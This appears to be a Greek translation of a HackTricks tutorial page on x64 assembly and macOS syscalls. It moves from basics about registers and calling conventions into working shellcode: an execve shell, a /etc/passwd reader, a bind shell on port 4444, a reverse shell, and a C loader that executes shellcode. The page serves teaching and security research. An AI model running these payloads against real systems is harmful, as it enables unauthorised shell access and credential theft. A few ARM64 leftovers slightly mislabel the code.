# <span class="translation-source-anchor" id="introduction-to-x64"></span>Εισαγωγή στο x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Εισαγωγή στο x64**

Το x64, γνωστό και ως x86-64 ή AMD64, είναι η επέκταση 64 bit της αρχιτεκτονικής συνόλου εντολών x86. Παραμένει ευρέως διαδεδομένο σε επιτραπέζιους υπολογιστές και διακομιστές και είναι η αρχιτεκτονική που χρησιμοποιούν οι Mac με επεξεργαστές Intel· οι Mac με Apple silicon χρησιμοποιούν arm64. Τα εγχειρίδια αρχιτεκτονικής της Intel ορίζουν τους καταχωρητές, το σύνολο εντολών και τις καταστάσεις λειτουργίας που συνοψίζονται παρακάτω. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Καταχωρητές**

Το x64 επεκτείνει την αρχιτεκτονική x86 και διαθέτει **16 καταχωρητές γενικής χρήσης** με τις ονομασίες `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` και `r8` έως `r15`. Καθένας από αυτούς μπορεί να αποθηκεύσει μια τιμή **64 bit** (8 byte). Αυτοί οι καταχωρητές διαθέτουν επίσης υποκαταχωρητές 32, 16 και 8 bit, για συμβατότητα και συγκεκριμένες εργασίες.

1. **`rax`** - Παραδοσιακά χρησιμοποιείται για **τιμές επιστροφής** από συναρτήσεις.
2. **`rbx`** - Συχνά χρησιμοποιείται ως **καταχωρητής βάσης** για λειτουργίες μνήμης.
3. **`rcx`** - Χρησιμοποιείται συνήθως για **μετρητές βρόχων**.
4. **`rdx`** - Χρησιμοποιείται σε διάφορους ρόλους, μεταξύ άλλων σε αριθμητικές πράξεις διευρυμένης ακρίβειας.
5. **`rbp`** - **Δείκτης βάσης** του πλαισίου στοίβας.
6. **`rsp`** - **Δείκτης στοίβας**, που παρακολουθεί την κορυφή της στοίβας.
7. **`rsi`** και **`rdi`** - Χρησιμοποιούνται ως δείκτες **πηγής** και **προορισμού** σε λειτουργίες συμβολοσειρών/μνήμης.
8. **`r8`** έως **`r15`** - Πρόσθετοι καταχωρητές γενικής χρήσης που εισήχθησαν στο x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Σύμβαση κλήσης**

Η σύμβαση κλήσης του x64 διαφέρει ανάλογα με το λειτουργικό σύστημα. Για παράδειγμα:

- **Windows**: Οι πρώτες **τέσσερις παράμετροι** περνούν στους καταχωρητές **`rcx`**, **`rdx`**, **`r8`** και **`r9`**. Οι υπόλοιπες παράμετροι ωθούνται στη στοίβα. Η τιμή επιστροφής βρίσκεται στο **`rax`**.
- **System V (χρησιμοποιείται συνήθως σε συστήματα τύπου UNIX)**: Οι πρώτες **έξι παράμετροι ακέραιου τύπου ή δείκτη** περνούν στους καταχωρητές **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, και **`r9`**. Η τιμή επιστροφής βρίσκεται επίσης στο **`rax`**.

Αν η συνάρτηση έχει περισσότερες από έξι εισόδους, οι **υπόλοιπες περνούν στη στοίβα**. Το **RSP**, ο δείκτης στοίβας, πρέπει να είναι **ευθυγραμμισμένο σε όριο 16 byte**, δηλαδή η διεύθυνση στην οποία δείχνει πρέπει να διαιρείται με το 16 πριν από κάθε κλήση. Αυτό σημαίνει ότι κανονικά θα έπρεπε να διασφαλίζουμε πως το RSP είναι σωστά ευθυγραμμισμένο στο shellcode μας πριν από μια κλήση συνάρτησης. Ωστόσο, στην πράξη, οι κλήσεις συστήματος συχνά λειτουργούν ακόμη κι αν δεν πληρούται αυτή η απαίτηση.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Σύμβαση κλήσεων στη Swift

Η Swift έχει τη δική της **σύμβαση κλήσης** που μπορείτε να βρείτε στο [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Συνήθεις εντολές**

Οι εντολές x64 διαθέτουν ένα πλούσιο σύνολο, διατηρώντας τη συμβατότητα με παλαιότερες εντολές x86 και εισάγοντας νέες.

- **`mov`**: **Μεταφέρει** μια τιμή από έναν **καταχωρητή** ή μια **θέση μνήμης** σε έναν άλλον.
  - Παράδειγμα: `mov rax, rbx` — Μεταφέρει την τιμή από το `rbx` στο `rax`.
- **`push`** και **`pop`**: Ωθούν τιμές στη **στοίβα** ή τις αφαιρούν από αυτήν.
  - Παράδειγμα: `push rax` — Ωθεί την τιμή του `rax` στη στοίβα.
  - Παράδειγμα: `pop rax` — Αφαιρεί την κορυφαία τιμή από τη στοίβα και την τοποθετεί στο `rax`.
- **`add`** και **`sub`**: Πράξεις **πρόσθεσης** και **αφαίρεσης** .
  - Παράδειγμα: `add rax, rcx` — Προσθέτει τις τιμές των `rax` και `rcx` και αποθηκεύει το αποτέλεσμα στο `rax`.
- **`mul`** και **`div`**: Πράξεις **πολλαπλασιασμού** και **διαίρεσης** . Σημείωση: αυτές οι εντολές έχουν συγκεκριμένη συμπεριφορά ως προς τη χρήση των τελεστέων.
- **`call`** και **`ret`**: Χρησιμοποιούνται για την **κλήση** και την **επιστροφή από συναρτήσεις**.
- **`int`**: Χρησιμοποιείται για την ενεργοποίηση μιας **διακοπής** λογισμικού. Π.χ., η `int 0x80` χρησιμοποιούνταν για κλήσεις συστήματος σε Linux με x86 32 bit.
- **`cmp`**: **Συγκρίνει** δύο τιμές και ορίζει τις σημαίες της CPU με βάση το αποτέλεσμα.
  - Παράδειγμα: `cmp rax, rdx` — Συγκρίνει το `rax` με το `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: Εντολές **υπό συνθήκη άλματος** που αλλάζουν τη ροή ελέγχου με βάση τα αποτελέσματα ενός προηγούμενου `cmp` ή μιας δοκιμής.
  - Παράδειγμα: Μετά από μια εντολή `cmp rax, rdx`, η `je label` — Μεταβαίνει στην `label` αν το `rax` είναι ίσο με το `rdx`.
- **`syscall`**: Χρησιμοποιείται για **κλήσεις συστήματος** σε ορισμένα συστήματα x64 (όπως τα σύγχρονα Unix).
- **`sysenter`**: Μια βελτιστοποιημένη εντολή **κλήσης συστήματος** σε ορισμένες πλατφόρμες.

### <span class="translation-source-anchor" id="function-prologue"></span>**Πρόλογος συνάρτησης**

1. **Αποθήκευση του παλιού δείκτη βάσης στη στοίβα**: `push rbp` (αποθηκεύει τον δείκτη βάσης του καλούντος)
2. **Μεταφορά του τρέχοντος δείκτη στοίβας στον δείκτη βάσης**: `mov rbp, rsp` (ορίζει τον νέο δείκτη βάσης για την τρέχουσα συνάρτηση)
3. **Δέσμευση χώρου στη στοίβα για τοπικές μεταβλητές**: `sub rsp, <size>` (όπου το `<size>` είναι ο αριθμός των απαιτούμενων byte)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Επίλογος συνάρτησης**

1. **Μεταφορά του τρέχοντος δείκτη βάσης στον δείκτη στοίβας**: `mov rsp, rbp` (αποδέσμευση των τοπικών μεταβλητών)
2. **Αφαίρεση του παλιού δείκτη βάσης από τη στοίβα**: `pop rbp` (επαναφέρει τον δείκτη βάσης του καλούντος)
3. **Επιστροφή**: `ret` (επιστρέφει τον έλεγχο στον καλούντα)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>κλήσεις συστήματος

Υπάρχουν διαφορετικές κατηγορίες κλήσεων συστήματος· [**μπορείτε να τις βρείτε εδώ**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Στη συνέχεια, μπορείτε να βρείτε τον αριθμό κάθε κλήσης συστήματος [**σε αυτήν τη διεύθυνση URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Επομένως, για να καλέσετε την κλήση συστήματος `open` (**5**) από την **κατηγορία Unix/BSD** , πρέπει να την προσθέσετε: `0x2000000`

Άρα, ο αριθμός κλήσης συστήματος για την κλήση της open θα ήταν `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Κώδικες κελύφους

Για μεταγλώττιση:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Για εξαγωγή των byte:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Κώδικας C για τη δοκιμή του κώδικα κελύφους</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Κέλυφος

Τα παρακάτω ελάχιστα παραδείγματα καλούν την `execve` χρησιμοποιώντας τη σύμβαση κλήσεων συστήματος macOS x86-64:

Για την αντίστοιχη υλοποίηση ARM64 και την αρχική πηγή shellcode, δείτε τη [σελίδα βασικής συναρμολόγησης ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Ανάγνωση με cat

Ο στόχος είναι να εκτελεστεί η `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`, επομένως το δεύτερο όρισμα (x1) είναι ένας πίνακας παραμέτρων (στη μνήμη, αυτό σημαίνει μια στοίβα διευθύνσεων).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Κλήση εντολής με sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Κέλυφος σύνδεσης

Bind shell από [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) στη **θύρα 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Αντίστροφο κέλυφος

Αντίστροφο κέλυφος από [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Αντίστροφο κέλυφος προς **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Intel - Εγχειρίδια προγραμματιστών λογισμικού για τις αρχιτεκτονικές Intel 64 και IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - Κώδικας κελύφους bind shell για macOS στη θύρα TCP 4444 (χωρίς μηδενικά)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - Κώδικας κελύφους αντίστροφου shell για macOS στη διεύθυνση 127.0.0.1:4444](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
